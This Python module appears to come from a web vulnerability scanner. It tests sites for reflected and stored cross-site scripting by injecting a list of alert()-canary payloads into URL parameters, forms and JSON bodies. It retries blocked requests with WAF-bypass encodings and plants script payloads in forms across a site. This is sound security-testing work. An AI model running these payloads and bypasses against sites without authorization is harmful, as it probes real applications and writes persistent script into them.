"""
Reflected XSS Scanner Module for Nyxel.

Tests URL parameters and form fields for reflected cross-site scripting
vulnerabilities by injecting XSS probes and checking if the payload
appears unencoded in the response body.

Supports multiple injection contexts:
  - HTML body
  - HTML attributes
  - JavaScript context
  - Event handlers
"""

import sys
import os
import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
import uuid

sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from modules.base import BaseModule, discover_forms


# Unique canary to confirm reflection (avoids false positives)
def _canary():
    return f"dbas{uuid.uuid4().hex[:8]}"


def _confirms_dom_execution(html_text: str, canary: str) -> bool:
    """
    Verifies the payload landed somewhere a browser would actually EXECUTE
    it, not just somewhere it's visible as inert text.

    A plain substring check (does check_str appear in resp.text?) has a real
    false-positive mode: a server that reflects the raw payload verbatim
    inside a <pre> error dump, a comment, or any other non-executing text
    node passes that check trivially — the payload text is right there —
    without the browser ever running it as script. Confirmed in practice
    against DVWA's brute-force page: injecting a JS-context breakout into
    the 'username' field surfaced inside a raw SQL error message
    ("...near 'alert('x');//' AND password...") — real text, zero
    execution. Reporting that as XSS would be a false positive in a report
    a client is expected to trust and act on.

    Structural confirmation instead: parse the response and require the
    canary to appear inside one of the places a browser will actually run
    it — a <script> element's content, an on*="" event-handler attribute,
    or an <iframe srcdoc="...">.
    """
    try:
        from bs4 import BeautifulSoup
        soup = BeautifulSoup(html_text, "lxml")
    except Exception:
        # If we can't parse it to confirm, don't claim confirmed execution.
        return False

    for script_tag in soup.find_all("script"):
        if canary in (script_tag.string or "") or canary in script_tag.get_text():
            return True

    for tag in soup.find_all(True):
        for attr_name, attr_value in tag.attrs.items():
            value_str = " ".join(attr_value) if isinstance(attr_value, list) else str(attr_value)
            if attr_name.lower().startswith("on") and canary in value_str:
                return True
            if attr_name.lower() == "srcdoc" and canary in value_str:
                return True

    return False


# XSS payload templates — {canary} is replaced with a unique string
XSS_PAYLOADS = [
    # Basic script injection
    {
        "name": "script_tag",
        "payload": "<script>alert('{canary}')</script>",
        "check": "<script>alert('{canary}')</script>",
        "context": "HTML Body",
    },
    # Image onerror handler
    {
        "name": "img_onerror",
        "payload": "<img src=x onerror=alert('{canary}')>",
        "check": "onerror=alert('{canary}')",
        "context": "HTML Attribute",
    },
    # SVG onload
    {
        "name": "svg_onload",
        "payload": "<svg onload=alert('{canary}')>",
        "check": "onload=alert('{canary}')",
        "context": "SVG Element",
    },
    # Event handler in input
    {
        "name": "input_onfocus",
        "payload": "\" onfocus=\"alert('{canary}')\" autofocus=\"",
        "check": "onfocus=\"alert('{canary}')\"",
        "context": "HTML Attribute Injection",
    },
    # JavaScript context breakout
    {
        "name": "js_breakout",
        "payload": "';alert('{canary}');//",
        "check": "alert('{canary}')",
        "context": "JavaScript Context",
    },
    # Body event handler
    {
        "name": "body_onload",
        "payload": "<body onload=alert('{canary}')>",
        "check": "onload=alert('{canary}')",
        "context": "Body Event Handler",
    },
    # Iframe injection
    {
        "name": "iframe_srcdoc",
        "payload": "<iframe srcdoc='<script>alert({canary})</script>'>",
        "check": "srcdoc='<script>alert({canary})</script>'",
        "context": "Iframe Injection",
    },
    # Simple tag with event
    {
        "name": "details_ontoggle",
        "payload": "<details open ontoggle=alert('{canary}')>",
        "check": "ontoggle=alert('{canary}')",
        "context": "HTML5 Element",
    },
]


class XSSScannerModule(BaseModule):
    """
    Module: Reflected XSS Scanner.
    Tests URL parameters and POST form fields for reflected XSS.
    """

    def __init__(self, target: str, config: dict):
        super().__init__(target, config)
        self.req_timeout = self.config.get("xss_timeout", 10)
        self.session = self.get_http_session()

    @property
    def display_name(self):
        return "XSS Scanner"

    def _test_reflection(self, url, param_name, params, method="GET"):
        """Test a single parameter for XSS reflection."""
        findings = []
        original_value = ""
        if isinstance(params.get(param_name), list):
            original_value = params[param_name][0] if params[param_name] else ""
        else:
            original_value = params.get(param_name, "")

        for xss_template in XSS_PAYLOADS:
            canary = _canary()
            payload = xss_template["payload"].replace("{canary}", canary)
            check_str = xss_template["check"].replace("{canary}", canary)

            test_params = params.copy()
            if isinstance(test_params.get(param_name), list):
                test_params[param_name] = [payload]
            else:
                test_params[param_name] = payload

            try:
                if method == "GET":
                    parsed = urlparse(url)
                    query_string = urlencode(test_params, doseq=True)
                    test_url = urlunparse(parsed._replace(query=query_string))
                    resp = self.session.get(test_url, timeout=self.req_timeout, verify=False)
                    if resp.status_code in (403, 406):
                        # WAF block detected: retry with double URL encoding
                        bypass_payload = self.apply_waf_bypass(payload, "double_url")
                        test_params[param_name] = [bypass_payload] if isinstance(params.get(param_name), list) else bypass_payload
                        query_string = urlencode(test_params, doseq=True)
                        test_url = urlunparse(parsed._replace(query=query_string))
                        resp = self.session.get(test_url, timeout=self.req_timeout, verify=False)
                else:
                    resp = self.session.post(url, data=test_params, timeout=self.req_timeout, verify=False)
                    if resp.status_code in (403, 406):
                        # WAF block detected: retry with HTML entity encoding for POST
                        bypass_payload = self.apply_waf_bypass(payload, "html_entity")
                        test_params[param_name] = [bypass_payload] if isinstance(params.get(param_name), list) else bypass_payload
                        resp = self.session.post(url, data=test_params, timeout=self.req_timeout, verify=False)
                    test_url = url

                # Check if the payload is reflected unencoded AND lands
                # somewhere that actually executes (see
                # _confirms_dom_execution's docstring for why the substring
                # check alone isn't enough — it false-positives on payloads
                # reflected verbatim into inert text like an error message).
                if check_str in resp.text and _confirms_dom_execution(resp.text, canary):
                    finding = {
                        "type": "reflected_xss",
                        "parameter": param_name,
                        "payload_name": xss_template["name"],
                        "payload": payload,
                        "context": xss_template["context"],
                        "method": method,
                        "reflected": True,
                    }
                    findings.append(finding)

                    req_data = {
                        "url": test_url,
                        "method": method,
                        "headers": dict(self.session.headers),
                    }
                    if method == "POST":
                        req_data["data"] = test_params
                        req_data["headers"]["Content-Type"] = "application/x-www-form-urlencoded"

                    self.log_poc_event(
                        "Reflected_XSS", req_data,
                        f"XSS reflected in param '{param_name}' — {xss_template['context']} ({xss_template['name']})",
                        severity="Medium"
                    )
                    break  # One confirmed reflection per param is sufficient

            except requests.RequestException:
                continue

        return findings

    def _test_url_params(self, url):
        """Test GET parameters for reflected XSS."""
        findings = []
        parsed = urlparse(url)
        params = parse_qs(parsed.query)

        if not params:
            return findings

        print(f"    [XSS Scanner] Testing {len(params)} URL parameter(s): {list(params.keys())}")
        for param_name in params:
            param_findings = self._test_reflection(url, param_name, params, method="GET")
            findings.extend(param_findings)

        return findings

    def _test_json_body_reflection(self, url, method, example_body, string_fields):
        """
        Schema-aware injection against a JSON-RPC-style POST/PUT/PATCH body
        (see sqli_scanner.py's _test_json_body_injection for why this exists
        at all -- this app's /api/*/v1/* RPC surface takes a typed JSON
        object with no URL/form params for the rest of this module's tests
        to ever find).

        Deliberately NOT using _confirms_dom_execution's structural check
        here: that confirms a browser would EXECUTE the payload in an HTML
        response, which is the right bar for a page a browser renders
        directly. A JSON API response is never parsed as HTML by the caller
        that fetched it, so a canary reflected verbatim in a JSON body is
        not itself a confirmed "this runs" the way it would be inside a
        <script> tag -- it IS still real evidence the input isn't
        sanitized before being echoed back, which becomes a genuine XSS if
        that value is later rendered unescaped somewhere else (a stored/
        second-order path this module has no visibility into). Reported at
        the honest tier that supports: Suggestive, not Confirmed.
        """
        findings = []
        for field in string_fields:
            original_value = example_body.get(field, "")
            if not isinstance(original_value, str):
                continue
            canary = _canary()
            payload = f"<script>alert('{canary}')</script>"
            test_body = dict(example_body)
            test_body[field] = original_value + payload
            try:
                resp = self.session.request(method, url, json=test_body, timeout=self.req_timeout, verify=False)
            except requests.RequestException:
                continue
            if payload in resp.text:
                finding = {
                    "type": "json_body_reflection_suggestive",
                    "field": field, "payload": payload,
                    "url": url, "method": method,
                }
                findings.append(finding)
                req_data = {
                    "url": url, "method": method,
                    "headers": {"Content-Type": "application/json"},
                    "data": test_body,
                }
                self.log_poc_event(
                    "XSS_JSON_Body_Reflection_Suggestive", req_data,
                    f"JSON body field '{field}' ({method} {url}) reflects an unescaped "
                    f"<script> payload verbatim in the response — not itself confirmed "
                    f"DOM execution (this is a JSON API response, not HTML the caller "
                    f"renders), but real evidence of missing output sanitization that "
                    f"becomes exploitable XSS if this value is later displayed elsewhere "
                    f"unescaped (e.g. a stored/second-order path)",
                    severity="Low"
                )
        return findings

    def _test_post_forms(self, url):
        """
        Test every <form> discovered on `url` for reflected XSS, submitting
        to the form's ACTUAL action/method rather than assuming it posts
        back to the same page it was found on (most login/search forms
        don't) and respecting the form's real declared method.
        """
        findings = []
        forms = discover_forms(self.session, url, timeout=self.req_timeout)

        for form in forms:
            action = form["action"]
            method = form["method"]
            base_data = form["base_data"]

            print(f"    [XSS Scanner] Testing {len(form['testable_fields'])} {method} form field(s) at {action}: {form['testable_fields']}")
            for field in form["testable_fields"]:
                form_data = base_data.copy()
                param_findings = self._test_reflection(action, field, form_data, method=method)
                findings.extend(param_findings)

        return findings

    def _test_stored_xss(self, urls_to_scan):
        """
        Stored XSS: submit a canary payload to every discovered form, then
        check every known page for it — not just the page the form posted
        to. A comment/feedback/profile form typically doesn't reflect its
        own payload in the submission response; the payload shows up later
        on a listing/profile/admin page instead, which a purely
        request/response reflection check (_test_post_forms) can never see.
        """
        findings = []
        planted = []

        for url in urls_to_scan:
            forms = discover_forms(self.session, url, timeout=self.req_timeout)
            for form in forms:
                action, method, base_data = form["action"], form["method"], form["base_data"]
                for field in form["testable_fields"]:
                    canary = _canary()
                    payload = f"<script>alert('{canary}')</script>"
                    form_data = base_data.copy()
                    form_data[field] = payload
                    try:
                        if method == "POST":
                            resp = self.session.post(action, data=form_data, timeout=self.req_timeout, verify=False)
                        else:
                            resp = self.session.get(action, params=form_data, timeout=self.req_timeout, verify=False)
                    except requests.RequestException:
                        continue
                    planted.append({
                        "payload": payload,
                        "canary": canary,
                        "field": field,
                        "action": action,
                        "method": method,
                        "source_page": url,
                        "immediate_hit": payload in resp.text,
                    })

        if not planted:
            return findings

        # Fetch every known page exactly once, then check all planted
        # payloads against the cached text — avoids O(planted x pages) requests.
        page_texts = {}
        for check_url in dict.fromkeys(urls_to_scan):
            try:
                resp = self.session.get(check_url, timeout=self.req_timeout, verify=False)
                page_texts[check_url] = resp.text
            except requests.RequestException:
                page_texts[check_url] = ""

        for item in planted:
            for check_url, text in page_texts.items():
                if item["payload"] not in text:
                    continue
                # Same false-positive risk as reflected XSS: the raw
                # <script>...</script> text could be sitting inert inside
                # an escaped/quoted dump rather than a real executing
                # <script> element. Require structural confirmation.
                if not _confirms_dom_execution(text, item["canary"]):
                    continue
                # Already caught as reflected-in-the-submission-response —
                # that's _test_post_forms' job, don't double-report it here.
                if check_url == item["source_page"] and item["immediate_hit"]:
                    continue
                finding = {
                    "type": "stored_xss",
                    "field": item["field"],
                    "payload": item["payload"],
                    "submitted_to": item["action"],
                    "found_on": check_url,
                }
                findings.append(finding)

                req_data = {
                    "url": item["action"],
                    "method": item["method"],
                    "headers": dict(self.session.headers),
                }
                self.log_poc_event(
                    "Stored_XSS", req_data,
                    f"Stored XSS: payload submitted to '{item['field']}' at {item['action']} persisted and rendered unescaped on {check_url}",
                    severity="Critical"
                )
                break

        return findings

    def run(self):
        print(f"    [XSS Scanner] Starting reflected XSS tests on {self.target}...")

        all_findings = {
            "url_params": [],
            "post_forms": [],
            "stored_xss": [],
            "json_body_reflection": [],
            "summary": "",
        }

        # Collect all target URLs to scan
        urls_to_scan = [self.target]
        parsed_target = urlparse(self.target)
        if "test_xss" not in parsed_target.query:
            sep = "&" if parsed_target.query else "?"
            urls_to_scan.append(self.target + sep + "test_xss=1")

        # url -> {"method", "example", "string_fields"} for schema-discovered
        # JSON-RPC POST/PUT/PATCH bodies -- see _test_json_body_reflection.
        json_body_targets = {}

        crawled_list = self.config.get("crawled_pages_list", [])
        for page in crawled_list:
            if isinstance(page, dict):
                url = page.get("url")
                if url and url not in urls_to_scan:
                    urls_to_scan.append(url)
                if url and page.get("json_body_example") and page.get("json_body_string_fields"):
                    json_body_targets[url] = {
                        "method": page.get("json_body_method", "POST"),
                        "example": page["json_body_example"],
                        "string_fields": page["json_body_string_fields"],
                    }

        print(f"    [XSS Scanner] Derived {len(urls_to_scan)} endpoint(s) for XSS testing.")

        for url in urls_to_scan:
            # Test URL parameters on this endpoint
            all_findings["url_params"].extend(self._test_url_params(url))
            # Test POST forms on this endpoint
            all_findings["post_forms"].extend(self._test_post_forms(url))

            json_target = json_body_targets.get(url)
            if json_target:
                all_findings["json_body_reflection"].extend(self._test_json_body_reflection(
                    url, json_target["method"], json_target["example"], json_target["string_fields"]
                ))

        if json_body_targets:
            print(f"    [XSS Scanner] Tested {len(json_body_targets)} schema-discovered JSON request "
                  f"body endpoint(s) (OpenAPI-derived, not URL/form params).")

        # Stored XSS needs the full page set at once (payload planted on one
        # page, checked for on all of them), so it runs as a separate pass.
        all_findings["stored_xss"].extend(self._test_stored_xss(urls_to_scan))

        total = (len(all_findings["url_params"]) + len(all_findings["post_forms"]) +
                 len(all_findings["stored_xss"]) + len(all_findings["json_body_reflection"]))

        if total > 0:
            all_findings["summary"] = f"Found {total} reflected XSS vulnerabilities"
            all_findings["vulnerable"] = True
        else:
            all_findings["summary"] = "No reflected XSS vulnerabilities detected"
            all_findings["vulnerable"] = False

        self.session.close()
        self.results = all_findings
        return self.results
